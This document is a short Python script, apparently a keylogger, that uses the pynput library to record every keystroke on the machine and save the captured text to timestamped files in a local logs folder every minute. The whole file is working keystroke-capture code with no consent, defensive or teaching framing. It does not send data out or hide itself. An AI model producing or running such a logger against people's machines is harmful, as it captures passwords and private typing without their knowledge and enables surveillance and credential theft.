from pynput import keyboard
from datetime import datetime
import os
import threading

# Create logs directory
os.makedirs("logs", exist_ok=True)

# Global log buffer
log_buffer = ""
lock = threading.Lock()

# Interval to save logs (in seconds)
LOG_INTERVAL = 60  # change to 10 if you want to test quickly

def save_log():
    global log_buffer
    with lock:
        if log_buffer:
            filename = f"logs/log_{datetime.now().strftime('%Y-%m-%d_%H-%M-%S')}.txt"
            with open(filename, "a") as f:
                f.write(f"Log saved at {datetime.now()}\n")
                f.write(log_buffer + "\n")
            log_buffer = ""
    # Set up next timer
    threading.Timer(LOG_INTERVAL, save_log).start()

def on_press(key):
    global log_buffer
    try:
        with lock:
            log_buffer += key.char
    except AttributeError:
        with lock:
            if key == keyboard.Key.space:
                log_buffer += " "
            elif key == keyboard.Key.enter:
                log_buffer += "\n"
            elif key == keyboard.Key.tab:
                log_buffer += "[TAB]"
            elif key == keyboard.Key.backspace:
                log_buffer += "[BACKSPACE]"
            else:
                log_buffer += f"[{key.name.upper()}]"

# Start log saving cycle
save_log()

# Start listening to keyboard
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
